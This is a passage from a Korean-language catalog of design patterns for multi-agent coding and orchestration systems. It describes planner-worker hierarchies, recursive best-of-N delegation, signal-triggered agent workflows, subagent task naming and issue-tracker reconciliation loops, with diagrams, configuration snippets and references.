- **병렬 계획**: planner는 sub-planner를 만들 수 있어요. 그래서 계획 과정 자체도 병렬이고 재귀적이에요.
- **worker 분리**: worker는 자기 작업에만 집중해요. 다른 worker와 조율하는 일은 신경 쓰지 않아요.

**프롬프트가 아주 중요해요**: agent가 잘 조율하고, 비정상적인 동작을 피하고, 오랫동안 집중하게 하려면 프롬프트를 많이 실험해야 해요.

### Evidence

- **근거 등급:** `medium` (단일 벤더의 연구 블로그. 독립 검증 없음)
- **보고된 결과:** Cursor는 대규모 코드베이스(1M+ 줄)에서 수백 개의 동시 에이전트가 몇 주 동안 실행된다고 보고해요
- **논란:** 커뮤니티 토론에서 대표 브라우저 저장소가 공개된 상태로 컴파일되는지, 보고된 코드 줄 수가 부풀려졌는지 의문을 제기해요 ([Hacker News thread](https://news.ycombinator.com/item?id=46769965))
- **학술적 기반:** 계층적 강화학습(Feudal Networks, 2017; Options Framework, 1999)의 수십 년 연구가 계획과 실행 분리의 이론적 근거를 제공해요
- **다중 출처 검증:** Anthropic(initializer-maintainer), AMP(factory-over-assistant), GitHub Agentic Workflows의 보완적 구현이 이 패턴의 유용성을 확인해요

```mermaid
graph TD
    subgraph Planning_Layer
        P1[Planner Agent]
        P1 --> SP1[Sub-Planner: Area A]
        P1 --> SP2[Sub-Planner: Area B]
        P1 --> SP3[Sub-Planner: Area C]
    end

    subgraph Execution_Layer
        SP1 -->|creates tasks| W1[Worker 1]
        SP1 -->|creates tasks| W2[Worker 2]
        SP2 -->|creates tasks| W3[Worker 3]
        SP2 -->|creates tasks| W4[Worker 4]
        SP3 -->|creates tasks| W5[Worker 5]
    end

    subgraph Evaluation_Layer
        W1 -->|push changes| J[Judge Agent]
        W2 -->|push changes| J
        W3 -->|push changes| J
        W4 -->|push changes| J
        W5 -->|push changes| J
        J -->|continue?| P1
    end
```

### References

- [Scaling long-running autonomous coding](https://cursor.com/blog/scaling-agents) - 수백 개의 동시 agent를 몇 주 동안 실행한 내용을 다룬 Cursor 블로그 글
- [fastrender (the browser experiment repo)](https://github.com/wilsonzlin/fastrender) - 협업하는 병렬 AI 코딩 agent에 대한 연구라고 소개해요. 줄 수에는 이견이 있어요
- [Hacker News discussion](https://news.ycombinator.com/item?id=46769965) - 이 repo의 빌드 상태와 줄 수에 의문을 제기하는 독립적인 보고
- [FeUdal Networks for Hierarchical Reinforcement Learning (FuN)](https://arxiv.org/abs/1703.01161) - 계층적 RL에서 manager-worker 분리를 소개한 ICML 2017 논문 (Vezhnevets et al.)
- [The Options Framework](https://doi.org/10.1016/S0004-3702(99)00052-1) - 시간적 추상화로 계획-실행 계층을 만든 기초 연구 (Sutton et al., 1999)
- [Data-Efficient Hierarchical Reinforcement Learning (HIRO)](https://arxiv.org/abs/1805.08296) - 상위 planner와 하위 worker, off-policy 보정을 다룬 NeurIPS 2018 논문 (Nachum et al.)
- 관련 패턴: [Initializer-Maintainer Dual Agent Architecture](https://initializer-maintainer-dual-agent.md/)는 planner-worker-judge 계층 대신, 하나의 장기 실행 agent를 initializer와 maintainer로 나눠요. [Factory over Assistant](https://factory-over-assistant.md/)는 명시적인 planner와 judge 역할 대신, 자동 피드백 루프에 맞춰 병렬 자율 agent를 실행해요.

---

## Recursive Best-of-N Delegation

`recursive-best-of-n-delegation` · [View Original →](https://agentic-patterns.com/patterns/recursive-best-of-n-delegation/)

> 재귀 에이전트 트리에서 subtask마다 여러 후보 worker를 병렬로 돌리고, 테스트와 judge로 점수를 매겨 가장 좋은 결과를 위로 올림.

### Diagrams & Code

```mermaid
flowchart TD
    A[Parent task] --> B[Decompose into subtasks]
    B --> C1[Subtask 1]
    B --> C2[Subtask 2]

    C1 --> D1[Worker 1a]
    C1 --> D2[Worker 1b]
    C1 --> D3[Worker 1c]
    D1 --> J1[Judge + tests]
    D2 --> J1
    D3 --> J1
    J1 --> S1[Select best result 1]

    C2 --> E1[Worker 2a]
    C2 --> E2[Worker 2b]
    E1 --> J2[Judge + tests]
    E2 --> J2
    J2 --> S2[Select best result 2]

    S1 --> Z[Aggregate + continue recursion]
    S2 --> Z
```

### Problem

재귀 위임(parent agent → sub-agents → sub-sub-agents)은 큰 태스크를 분해하지만, 약한 sub-agent 결과 하나가 잘못된 가정, 빠진 파일, 나쁜 패치로 parent의 다음 단계를 오염시킬 수 있음. 오류가 트리 위로 누적되어 나쁜 leaf 하나가 전체를 망칠 수 있고, 순수 재귀는 불확실한 노드에서 병렬성을 충분히 쓰지 못함. 반면 구조 없는 best-of-N 병렬 시도는 분해 없이 같은 문제를 반복해 풀어 compute를 낭비함.

### Solution

재귀 에이전트 트리의 각 노드에서 더 확장하기 전에 현재 subtask에 best-of-N을 실행함. 1) parent가 태스크를 subtask로 분해함. 2) 각 subtask마다 격리된 sandbox에서 K개 후보 worker를 생성함(보통 K=2-5). 3) judge로 후보를 채점하고, 4) 최고 후보를 그 subtask의 canonical 결과로 선택해 올림. 5) judge 신뢰도가 낮거나 후보가 서로 다르면 불확실성을 escalate하고, 6) parent가 선택된 결과를 종합해 재귀를 계속함. 이 per-node best-of-N 트리는 self-consistency sampling과 RLM식 재귀를 합친 것이며, 문서화된 구현은 아님.

### When to use

- subtask를 나눌 수 있지만 각 조각이 까다로울 수 있음
- 테스트, 타입 체크, lint로 출력을 싸게 채점할 수 있음
- 마이그레이션이나 큰 리팩터링처럼 subtask 결과 하나가 틀리면 비용이 큼

### Avoid when

- 객관적 검사가 없고 judge 품질이 약함
- 비용이나 지연 예산으로 subtask당 여러 시도를 감당할 수 없음

### Trade-offs: Pros

- 단일 재귀보다 훨씬 견고함: 국소 불확실성에 추가 시도를 줌
- compute를 표적화함: 전체가 아닌 필요한 곳에 K를 씀
- sandbox 실행과 patch 기반 workflow와 자연스럽게 맞음

### Trade-offs: Cons

- 오케스트레이션 복잡도가 늘어남(judge, 채점, 신뢰도 임계값)
- K를 과하게 쓰면 비용과 지연이 커짐
- judge 품질이 병목이 되므로 가능하면 객관적 검사를 추가해야 함

### How to use it

다음과 같은 작업에 가장 잘 맞아요:

- 하위 작업을 *샤드로 나눌 수 있지만*, 각 샤드가 까다로울 수 있는 경우 (모호한 API 사용, 저장소별 규칙)
- 출력을 적은 비용으로 점수 매길 수 있는 경우 (unit test, type check, lint, golden file)
- "한 번의 잘못된 수"의 비용이 큰 경우 (migration diff, 보안에 민감한 변경, 대규모 refactor)

실용적인 기본값:

- 대부분의 하위 작업은 **K=2**로 시작해요
- "불확실성이 높은" 노드에서만 **K=5**로 늘려요 (judge 신뢰도가 낮음, 출력이 서로 충돌함, 테스트가 실패함)
- 평가 기준(rubric)을 명시적으로 유지해요: "테스트를 통과해야 함, diff는 최소로, 새 의존성 없음, 스타일 가이드를 따름"

### References

- [Self-Consistency (Wang et al. 2022): 다수결 투표로 best-of-N 샘플링의 기초를 만들어요](https://arxiv.org/abs/2203.11171)
- [Recursive Language Models (arXiv 2512.24601, 2025): 긴 컨텍스트를 처리하려고 재귀적으로 분해해요](https://arxiv.org/abs/2512.24601)
- [Tree-of-Thoughts (Yao et al. 2023): 평가 방법이 있는 트리 기반 추론이에요](https://arxiv.org/abs/2305.10601)
- [Labruno (GitHub): 병렬 샌드박스를 쓰고, LLM judge가 가장 좋은 구현을 골라요. 한 단계 best-of-N만 지원해요. README는 원래 제작자 nkkko를 밝혀요](https://github.com/nibzard/labruno-agent)
- [Daytona RLM Guide: 샌드박스 실행으로 재귀적으로 위임해요](https://www.daytona.io/docs/en/recursive-language-models/)
- 관련 패턴: [Adaptive Sandbox Fan-Out Controller](https://adaptive-sandbox-fanout-controller.md/)는 초기 신호로 병렬 샌드박스 묶음 하나의 크기를 조정해요. 이 패턴은 재귀 트리 안의 노드마다 후보 K개를 고정해요. [Sub-Agent Spawning](https://sub-agent-spawning.md/), [Swarm Migration Pattern](https://swarm-migration-pattern.md/), [Self-Critique / Evaluator loops](https://self-critique-evaluator-loop.md/)도 참고해요.

---

## Signal-Driven Agent Activation

`signal-driven-agent-activation` · [View Original →](https://agentic-patterns.com/patterns/signal-driven-agent-activation/)

> 외부 소스에서 구조화된 signal을 감시하고, threshold와 cooldown이 있는 선언적 규칙이 맞으면 미리 정의한 agent workflow를 시작함.

### Diagrams & Code

```bash
# Generic signal collector outputting JSON events
$ signal-watch --source webhook --filter "event=page_visit AND page=/pricing" \
  | jq '{type: "intent", source: "web", entity: .visitor_id, score: .engagement}'

{"type":"intent","source":"web","entity":"acme-corp","score":82}
```

```yaml
rules:
  - signal: intent
    condition: "score >= 70"
    action: enrich-and-engage
    cooldown: 24h

  - signal: anomaly
    condition: "severity == 'critical'"
    action: investigate-and-alert
    cooldown: 0

  - signal: drift
    condition: "delta > 0.05"
    action: retrain-pipeline
    cooldown: 7d
```

```bash
# Agent receives signal context and acts autonomously
$ agent run enrich-and-engage \
    --context '{"entity":"acme-corp","score":82,"source":"web"}' \
    --output json

{"status":"completed","actions_taken":["enriched_profile","sent_email"],"entity":"acme-corp"}
```

```text
┌─────────────┐     ┌──────────────┐     ┌───────────────┐
│   External   │────▶│   Signal     │────▶│  Activation   │
│   Sources    │     │  Collector   │     │    Rules      │
└─────────────┘     └──────────────┘     └───────┬───────┘
                                                  │
                                                  ▼
                                         ┌───────────────┐
                                         │    Agent       │
                                         │   Workflow     │
                                         └───────────────┘
```

### Problem

대부분의 agent workflow는 명령 기반임. 사용자가 prompt를 입력해야 agent가 동작하므로 병목이 생김. 영업, 보안, DevOps, 금융에서는 외부 signal(가격 페이지 방문, CVE 공개, 배포 실패, 주가 threshold 도달)이 행동 시점을 정하는데, 사람이 알아채고 prompt를 줄 때쯤이면 기회가 이미 지난 경우가 많음. dashboard polling이나 사람의 분류는 확장되지 않으므로 agent가 signal을 감시하고 스스로 활성화하는 장치가 필요함.

### Solution

외부 데이터 소스와 agent workflow 사이에 signal layer를 두어 agent 활성화를 사용자 명령과 분리함. 1) Signal Collector: 백그라운드 프로세스가 webhook, RSS, API polling, log tail, message queue를 감시하고 공통 event schema로 정규화함. 2) Activation Rules: signal을 workflow에 연결하는 선언적 규칙 집합이며, condition filter로 threshold를 정하고 cooldown으로 같은 대상의 반복 활성화를 막음. 3) Workflow Dispatch: 규칙이 발동하면 agent가 signal payload를 context로 받아 미리 정의한 workflow를 실행함. agent는 workflow 범위 안에서 완전한 자율성을 갖지만 그 범위를 넘지 못하며, 활성화 규칙이 guardrail 역할을 함.

### When to use

- 행동할 적절한 시점이 실패한 deploy나 새 CVE 같은 외부 이벤트에 달려 있음
- signal 양이 사람이 분류하기에 너무 많음
- 구조화된 signal 소스와 명확한 활성화 threshold가 있음

### Avoid when

- signal에 잡음이 많고 false positive가 많음
- 폭주하는 활성화를 막을 cooldown, rate limit, kill switch가 없음

### Trade-offs: Pros

- 사람의 분류 없이 적절한 시점에 agent가 행동함
- 사람 팀이 감시할 수 없는 signal 양까지 확장됨
- 조합 가능함. 새 signal 소스와 workflow를 독립적으로 붙일 수 있음
- 감사 가능함. 모든 행동을 특정 signal event로 추적할 수 있음

### Trade-offs: Cons

- false positive가 불필요한 workflow를 발동시킴(잡음 signal이 자원을 낭비함)
- signal 정규화에 초기 투자가 필요함
- signal → rule → workflow 체인 디버깅이 직접 명령보다 어려움
- cooldown과 rate limit을 강제하지 않으면 활성화가 폭주할 위험이 있음
- cold-start 문제: 규칙이 쓸모 있으려면 먼저 조정이 필요함

### How to use it

**신호 소스 하나와 워크플로 하나로 시작해요.** 사용 사례 예시:

- **DevOps**: 배포 로그를 모니터링해요 → 이상을 감지해요 → 롤백 조사를 시작해요
- **Security**: CVE 피드를 지켜봐요 → 의존성 목록과 대조해요 → 수정 PR을 열어요
- **Sales**: 구매 의도 신호를 추적해요 → 일치하는 계정 정보를 보강해요 → 아웃리치를 시작해요
- **Finance**: 가격 피드를 모니터링해요 → 임계값 돌파를 감지해요 → 헤지 전략을 실행해요

**사전 요구 사항:**

- CLI 우선 스킬 세트 (참고: CLI-First Skill Design)
- 구조화된 신호 소스 최소 1개
- 신호 유형별로 정한 활성화 임계값

**주요 고려 사항:**

- 신뢰를 쌓으려면 신뢰도가 높은 신호(오탐률이 낮은 신호)부터 시작해요
- 감사할 수 있도록 모든 활성화를 신호 맥락과 함께 기록해요
- 처음에는 쿨다운을 보수적으로 설정해요. 검증하면서 줄여요
- 모든 신호 기반 활성화를 멈추는 kill switch를 구현해요

**관련 패턴:**

- [Multi-Platform Webhook Triggers](https://multi-platform-webhook-triggers.md/)는 트리거 통합 자체를 만드는 방법을 다뤄요. Slack, Notion, Jira webhook과 멱등성, 서명 검사를 포함해요. 이 패턴은 그보다 한 단계 위에 있어요. 신호가 언제 워크플로를 시작할지 정하는 선언적 규칙 계층(임계값, 쿨다운, kill switch)이에요.
- [Proactive Trigger Vocabulary](https://proactive-trigger-vocabulary.md/)는 문서화된 트리거 문구를 매칭해서 사용자 입력을 스킬로 보내요. 이 패턴은 그 대신 외부 이벤트로 워크플로를 활성화해요. 사용자 입력은 관여하지 않아요.

### Evidence

- **운영 환경의 이벤트 시작형 에이전트 워크플로**: Will Larson이 내부 에이전트에 대해 쓴 글(December 2025)은 트리거를 에이전트 워크플로를 시작하는 방식으로 기록해요. 트리거에는 Notion webhook, Slack 메시지와 reacji, Jira webhook, 예약 이벤트가 있어요. 이 글은 팀이 쉽게 만들 수 있는 트리거 라이브러리를 유지해야 한다고 주장해요.
- **이벤트 기반 아키텍처**는 분산 시스템에서 이미 잘 자리 잡았어요(AWS EventBridge, Kafka). 이 패턴은 같은 원칙을 에이전트 활성화에 적용해요.
- Splunk SOAR, Palo Alto XSOAR 같은 **보안 오케스트레이션(SOAR)** 플랫폼은 신호 기반 플레이북 활성화를 핵심 방식으로 써요.
- **세일즈 인게이지먼트 플랫폼**은 자동 시퀀스를 시작할 때 의도 신호(6sense, Bombora)를 점점 더 많이 써요. 이것은 운영 환경에서 신호에서 행동으로 이어지는 파이프라인이 통한다는 것을 보여 줘요.

### References

- [Triggers for Agents — Will Larson, Irrational Exuberance (December 2025)](https://lethain.com/agents-triggers/) — 주요 출처예요. 운영 중인 내부 agent에서 agent workflow를 시작하는 이벤트 기반 trigger(webhook, Slack 메시지와 reacji, 예약 이벤트)를 설명해요. 이 글은 trigger 동작 방식과 도입을 다뤄요. 여기서 설명하는 선언형 threshold/cooldown 규칙 계층은 다루지 않아요.
- [Event-Driven Architecture (Martin Fowler)](https://martinfowler.com/articles/201701-event-driven.html)
- [SOAR Playbook Activation (Gartner)](https://www.gartner.com/en/information-technology/glossary/security-orchestration-automation-response-soar)
- [Dual-Use Tool Design (이 카탈로그)](https://dual-use-tool-design.md/)
- [CLI-Native Agent Orchestration (이 카탈로그)](https://cli-native-agent-orchestration.md/)

---

## Subject Hygiene for Task Delegation

`subject-hygiene` · [View Original →](https://agentic-patterns.com/patterns/subject-hygiene/)

> 모든 subagent task에 '동작 + 대상' 형태의 구체적인 subject를 요구하여, 위임한 작업 각각을 추적하고 참조하기 쉽게 유지함.

### Diagrams & Code

```mermaid
flowchart LR
    A[Need to delegate] --> B{Subject clear?}
    B -->|No| C[Define specific subject]
    C --> D[Action verb + target]
    D --> E[Reference-able description]
    E --> F[Invoke Task tool]
    B -->|Yes| F

    F --> G[Subagent with clear identity]
    G --> H[Traceable conversation]
    H --> I[Discussable results]

    style C fill:#ffebee
    style D fill:#e8f5e9
    style E fill:#e8f5e9
    style G fill:#e8f5e9
```

```text
[Action Verb] + [Target/Scope] + [Optional Context]
```

### Problem

Task tool로 subagent에 작업을 위임할 때 subject가 비어 있거나 일반적이면 대화를 추적할 수 없고(subagent가 무엇을 했는지 알 수 없음), 나중에 특정 작업을 참조할 수 없으며, subject가 빈 여러 subagent를 구분할 수 없음. 88개 session의 48회 Task 호출에서 빈 subject가 주요 문제로 확인됨(저자 자체 분석이며 저장소가 사라져 일화적 근거로 봐야 함). 이 패턴은 FIPA ACL, KQML 같은 multi-agent 통신 표준과 REST, MapReduce 같은 분산 시스템 naming 원칙에 근거를 둠.

### Solution

모든 Task tool 호출에 명확하고 구체적인 subject를 강제함. 이는 parallel spawning, factory over assistant, planner-worker 같은 모든 sub-agent 위임 패턴을 효과적으로 만드는 meta-pattern임. 좋은 subject는 1) 비어 있지 않고 2) 무엇을 하는지 구체적으로 설명하며 3) 나중에 참조할 수 있고 4) 명령형 동사와 명확한 대상이라는 naming 규칙을 따름. 호출 전에 길이(최소 3~4단어), 동사로 시작하는지, 대상을 명시하는지, '그 [subject] 했던 것'으로 가리킬 수 있는지 확인함. 템플릿은 [Action Verb] + [Target/Scope] + [Optional Context]이며, 예로 "research" 대신 "Analyze error handling in API routes"를 씀.

### When to use

- main agent가 Task tool로 subagent에 작업을 위임함
- 여러 subagent가 병렬로 실행됨
- 사용자나 main agent가 나중에 subagent 출력을 검토해야 함

### Avoid when

- workflow에 subagent 위임이 없음
- 아무도 다시 참조하지 않을 짧은 단일 위임

### Trade-offs: Pros

- subagent 대화를 추적할 수 있음
- 작업 항목을 참조할 수 있음
- 병렬 작업 결과를 더 명확하게 종합함
- 사용자와 소통이 나아짐
- 위임 문제 디버깅이 쉬워짐

### Trade-offs: Cons

- subject를 미리 생각해야 함
- subject 문자열이 길어짐(작은 부담)
- 기술적 강제 장치가 없어 규율이 필요함

### How to use it

**Task tool을 호출하기 전에**, subject가 모든 기준을 충족하는지 확인해요:

1. **길이 확인**: 최소 3-4 단어
2. **동작 확인**: 동사로 시작해요 (Explore, Analyze, Search, Find)
3. **대상 확인**: 무엇에 대해 동작하는지 밝혀요
4. **참조 확인**: 나중에 이 대화를 가리키며 "[subject]였던 그것"이라고 말할 수 있나요?

**좋은 subject의 템플릿:**

(코드는 위 Diagrams & Code에 있어요)

예시:

- "Explore + newsletter component + implementation details"
- "Search + codebase + for dark mode patterns"
- "Analyze + API routes + error handling approach"
- "Find + all OAuth + configuration files"

**안티패턴 방지:**

"Empty Subject Anti-Pattern"을 막아요. 이 안티패턴은 대화를 추적할 수 없게 하고, subagent 작업을 서로 구별할 수 없게 해요.

**관찰한 예시:**

작성자의 nibzard-web 세션에서 4개의 병렬 subagent를 쓴 사례예요 (자체 보고, 원본 데이터는 더 이상 공개하지 않아요):

- agent-a7911db: "Newsletter component exploration"
- agent-adeac17: "Modal pattern discovery"
- agent-a03b9c9: "Search implementation research"
- agent-b84c3d1: "Log page analysis"

명확한 subject가 있으면 메인 agent가 각 subagent의 결과를 종합할 수 있어요. 이 일반적인 방식은 Anthropic의 subagent 가이드와 맞아요. 이 가이드는 작업을 위임할 때 구체적이고 작업 범위에 맞는 설명을 쓰라고 해요. 독립적인 교차 도구 검증은 없어요. 이것은 측정한 결과가 아니라 실무 가이드로 다뤄요.

### References

- [Claude Code sub-agents documentation](https://code.claude.com/docs/en/sub-agents): 서브에이전트를 만들고 작업별 설명을 쓰는 방법에 대한 공식 안내예요 (원래 분석을 대신하는 현재 자료예요)
- 원래 근거 자료: 작성자의 88개 세션 Claude 분석(`github.com/nibzard/SKILLS-AGENTIC-LESSONS`)은 이제 열 수 없어요(HTTP 404). 그래서 위의 세션 수는 따로 검증할 수 없어요
- FIPA. "FIPA ACL Communicative Act Library Specification." 2002 - 작업을 추적하는 conversation-id가 있는 에이전트 통신 언어예요
- Smith, R. G. "The contract net protocol." IEEE Transactions on Computers 1980 - 분산 위임에서 작업을 식별하는 방법이에요
- 관련 패턴: [Sub-Agent Spawning](https://sub-agent-spawning.md/), [Parallel Tool Call Learning](https://parallel-tool-call-learning.md/)

---

## Tracker-as-Desired-State Reconciliation

`tracker-as-desired-state-reconciliation` · [View Original →](https://agentic-patterns.com/patterns/tracker-as-desired-state-reconciliation/)

> 매 tick마다 팀의 issue tracker에서 workflow 상태를 다시 읽어 agent dispatch를 도출하고, 로컬에는 짧은 claim만 유지하여 놓친 이벤트, 재시작, 사람의 수정이 모두 스스로 복구되게 함.

### Diagrams & Code

```mermaid
graph TD
    T[Issue tracker: workflow states = desired state] -->|list items in active states| R[Reconcile tick]
    R -->|diff vs observed| D[Dispatch within concurrency caps]
    D --> C[Claim lease: ephemeral, local]
    D --> A[Agent session]
    A -->|in_progress / handoff transition, PR link| T
    A -->|retry schedule, run history| S[(Local store: derived, not truth)]
    S -.->|rebuilt on restart| R
    H[Human moves a card] --> T
```

```javascript
every poll_interval:
  validate(state_contract)        # on failure: skip dispatch, keep serving
  reconcile(running)              # drop finished; cancel items no longer active
  candidates = tracker.list(state in active) - terminal - running - claimed
  for item in prioritize(candidates):
    if slots_available(item.state):
      claim(item)                 # local, ephemeral, rebuildable
      dispatch(item)              # transitions to in_progress as its first step

on turn_end(item):
  latest = tracker.get(item.id)   # re-read; do not trust the dispatch snapshot
  if latest.state in terminal:  release(item)   # human decided; do not overwrite
  elif handoff configured:      tracker.transition(item, handoff)
  else:                         schedule_recheck(item)
```

### Problem

장기 실행 agent를 dispatch하는 orchestrator는 어떤 작업이 있는지, 그 작업이 아직 필요한지를 계속 판단해야 하는데, 흔한 두 방식이 운영에서 실패함. edge-triggered dispatch는 webhook 전달이 유실되면 작업이 조용히 사라지고, 이벤트 재전송은 두 번째 agent를 시작시킴. orchestrator 내부 private queue는 board와 두 개의 system of record를 만들어 상태가 어긋나고, 사람이 card를 옮겨도 아무 효과가 없음. 두 실패의 근본 원인은 dispatch를 작업의 상태가 아니라 작업에 대한 이벤트에서 도출하는 데 있음.

### Solution

팀이 이미 운영하는 tracker를 desired-state store로 삼고 orchestrator를 그 위의 level-triggered reconciler로 만듦(Kubernetes의 'Edge-triggered behavior must be just an optimization' 원칙을 이식함). 1) 선언된 state contract: tracker 상태를 active, terminal, in_progress(선택), handoff(선택) 역할로 설정에서 나누고, handoff가 active에 없고 in_progress가 active에 있으며 집합이 겹치지 않는지 load 시점에 검증함. 2) reconcile tick: 고정 간격마다 active이고 terminal이 아닌 항목에서 실행 중인 것을 빼고 concurrency cap을 적용해 나머지를 dispatch하며, delta가 아니라 전체 desired 집합을 매번 새로 계산함. 3) 로컬 claim lease: 이중 dispatch를 막는 일회용 메모리 상태이며 재시작 후 관찰로 재구성됨. 4) write-back: agent가 상태를 전환하고 branch, PR URL, 실패 이유를 comment로 남겨 audit trail이 ticket에 쌓임. 관찰된 terminal 상태는 항상 대기 중인 write-back보다 우선하므로, 사람이 ticket을 닫으면 agent는 handoff 전환을 포기함.

### When to use

- 재시작과 재배포를 견뎌야 하는 장기 실행 agent fleet
- 사람과 agent가 같은 작업 항목을 취소하거나 우선순위를 바꿔야 함
- 팀이 이미 작업의 사회적 source of truth인 tracker를 운영함

### Avoid when

- 사람이 실행 내내 있는 일회성 또는 대화형 session
- ticket으로 표현할 수 없는 작업 항목(token 단위, request 단위, 1초 미만)
- latency 예산이 허용 가능한 최단 poll 간격보다 짧음

### Trade-offs: Pros

- 자가 복구: 놓친 이벤트, crash, 재배포, network partition이 다음 tick에 수렴하며 복구가 정상 경로라 항상 실행됨
- 대칭적인 사람 제어: card 이동이 곧 orchestration 동작이라 별도 승인 UI가 필요 없음
- 단일 system of record로 private queue와 board 사이 drift가 없음
- audit trail이 사람들이 이미 보는 ticket에 쌓임
- durable truth가 외부에 있어 orchestrator를 종료, 업그레이드, 이동하기 쉬움

### Trade-offs: Cons

- latency 하한과 quota 압박: dispatch가 poll 간격보다 빠를 수 없고 매 tick마다 tracker API 예산을 씀
- tracker가 강한 의존성이 됨: 장애, rate limit, data model이 그대로 제약이 됨
- 팀 board 쓰기 권한은 실제 피해 범위가 큼: 잘못된 전환 규칙이 ticket을 대량 이동시킬 수 있음
- state contract가 사람이 편집하는 workflow에 묶여 column 이름 변경 시 dispatch가 조용히 멈춤
- ticket noise: 매 turn마다 comment하면 사람용 ticket 기록이 나빠짐
- terminal 우선 규칙 때문에 거의 끝난 작업이 사람의 결정으로 버려질 수 있음

### How to use it

- **네 개가 아니라 두 개의 집합으로 시작하세요.** `active`와 `terminal`만으로도 스스로 복구하는 dispatch를 얻어요. 보드에 작업 시작을 보여야 하면 `in_progress`를 더하세요. 끝난 turn이 사람이 보는 곳에 항목을 두어야 하면 `handoff`를 더하세요.
- **poll 간격은 조급함이 아니라 tracker의 rate limit으로 정하세요.** reconciliation 비용은 tick마다 목록 query 하나예요. webhook이 있으면 유지하세요. 하지만 webhook은 이른 tick을 부르는 힌트로만 연결하세요. dispatch의 유일한 경로로 쓰지 마세요. 이것이 "edge-triggered behavior must be just an optimization" 조항이에요. 이렇게 하면 실패해도 결과는 *잃는 것*이 아니라 *느려지는 것*에 머물러요.
- **side effect는 항목 ID에서 만들어 idempotent하게 하세요.** branch 이름, workspace 경로, comment 마커를 ticket key로 만들면, 중복 dispatch가 작업을 둘로 나누지 않아요. 대신 눈에 보이게 충돌해요.
- **write-back 전마다 다시 읽으세요.** dispatch 때 찍어 둔 상태는 turn이 끝날 때쯤 몇 분이나 몇 시간 지난 상태예요.
- **write-back은 판단이 아니라 관찰한 이벤트에만 하세요.** 쓸모 있는 기준이 있어요. reconciler는 *관찰한 것을 알리는* 상태(작업 시작, turn 끝남, pull request merge됨)를 쓸 수 있어요. 하지만 *작업에 대한 의견을 나타내는* 상태(완료됨, 거절됨)는 쓰면 안 돼요. 쓰는 지점을 나열하고 목록을 짧게 두세요. 지점이 하나 늘 때마다 agent가 사람의 결정을 뒤집을 길이 하나 늘어요.
- **동시 실행 수를 전체로만이 아니라 상태별로 제한하세요.** 그러면 넘치는 column 하나가 보드의 나머지를 굶기지 않아요.
- **tracker column의 이름 변경을 production 변경으로 다루세요.** 상태 계약은 엔지니어가 아닌 사람도 고칠 수 있는 workflow에 묶여 있어요. 로드할 때 검증하세요. 설정한 상태가 더는 없으면 경보를 울리세요. 그러지 않으면 dispatch가 로그에 아무것도 남기지 않고 조용히 멈춰요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - write-back 절반은 이미 주요 tracker 업체의 공식 가이드예요. Linear는 agent 개발자에게 이렇게 안내해요: "사람이 agent에게 위임한 issue가 `started`, `completed`, `canceled` 상태 유형이 아니면, agent가 작업을 시작할 때 issue를 `started`의 첫 번째 상태로 옮기세요."
  - tracker 항목을 agent 배정 단위로 쓰는 방식은 이미 대규모로 쓰여요. GitHub의 coding agent는 배정된 issue에서 작업하고 "배정된 각 작업마다 pull request를 정확히 하나만 열 수 있어요". 이것은 항목별 idempotency 한계예요. 이 패턴이 claim으로 강제하는 제약과 같아요.
  - level-triggered 원칙 자체는 핵심 역할을 해요. 이 원칙은 agent 시스템 밖의 control plane에서 오래 검증됐어요. Kubernetes architecture design proposals가 이 원칙을 명시하고, 모든 Kubernetes controller가 이 원칙을 구현해요.
- **검증되지 않음 / 불명확:**
  - edge-triggered와 level-triggered agent 배정을 장기간 비교한 공개 자료가 없어요(작업 유실률, 중복률, 평균 복구 시간). 여기의 신뢰성 주장은 구조에 근거해요. 측정값에 근거하지 않아요.
  - 위 업체 구현은 write-back 절반을 채택해요. 하지만 배정 자체가 reconcile 방식인지 event 기반인지 공개 문서에 없어요. 그래서 이 구현들은 전체 루프가 아니라 형태만 뒷받침해요.

### References

- [Kubernetes architecture design principles](https://github.com/kubernetes/design-proposals-archive/blob/main/architecture/principles.md) — 이 패턴이 옮겨 온 레벨 기반 제어 원칙이에요. "Edge-triggered behavior must be just an optimization"(엣지 트리거 동작은 최적화일 뿐이어야 해요)
- [Kubernetes controllers](https://kubernetes.io/docs/concepts/architecture/controller/) — 원래 환경의 조정(reconciliation) 루프예요. "controllers are control loops that watch the state of your cluster, then make or request changes where needed"(컨트롤러는 클러스터 상태를 지켜보고, 필요한 곳에서 변경을 하거나 요청하는 제어 루프예요)
- [Linear — agent interaction best practices](https://linear.app/developers/agent-best-practices) — 위임받은 이슈를 에이전트가 started 상태로 옮기라고 안내하는 벤더 가이드예요. write-back 절반을 따로 확인해 줘요.
- [GitHub Copilot coding agent](https://docs.github.com/en/copilot/concepts/agents/coding-agent/about-coding-agent) — 트래커 항목을 작업 배정 단위로 써요. 작업 하나에 pull request 하나로 멱등성을 제한해요.
- [Sortie](https://github.com/sortie-ai/sortie) (Apache-2.0) — 전체 루프를 구현한 오픈 소스예요. 상태 계약과 검증 규칙은 [configuration](https://github.com/sortie-ai/sortie/blob/main/docs/architecture/06-configuration-specification.md)에 있어요. claim lease와 terminal-wins 순서는 [the orchestration state machine](https://github.com/sortie-ai/sortie/blob/main/docs/architecture/07-orchestration-state-machine.md)에 있어요. tick은 [polling and reconciliation](https://github.com/sortie-ai/sortie/blob/main/docs/architecture/08-polling-scheduling-and-reconciliation.md)에 있어요. 밝힘: 저는 메인테이너예요.

---

## Workspace-Native Multi-Agent Orchestration

`workspace-native-multi-agent-orchestration` · [View Original →](https://agentic-patterns.com/patterns/workspace-native-multi-agent-orchestration/)

> 팀의 workspace 플랫폼 안에서 agent를 실행해, 사람과 같은 memory, knowledge source, event trigger, integration을 공유하게 함.

### Diagrams & Code

```mermaid
graph TD
  A[User task/trigger] --> B[Workspace state + memory]
  B --> C[Agent workflow coordinator]
  C --> D1[Agent A: Research]
  C --> D2[Agent B: Synthesis]
  C --> D3[Agent C: Delivery]
  D1 --> B
  D2 --> B
  D3 --> E[Tool integrations / external actions]
```

### Problem

많은 팀은 agent 도구가 일상 협업 환경과 분리되어 있어 agentic workflow 운영에 어려움을 겪음. 그 결과 context가 흩어지고, integration이 깨지기 쉽고, 설정 부담이 큼. 비개발자는 agent를 만들고 버전 관리하기 어렵고, context, memory, knowledge source가 임시 시스템에 흩어짐. multi-agent workflow는 routing, event trigger, state 전달을 위한 별도 연결 코드가 필요하고, issue tracker, 문서, chat, CRM 같은 운영 도구와의 연동 비용이 큼.

### Solution

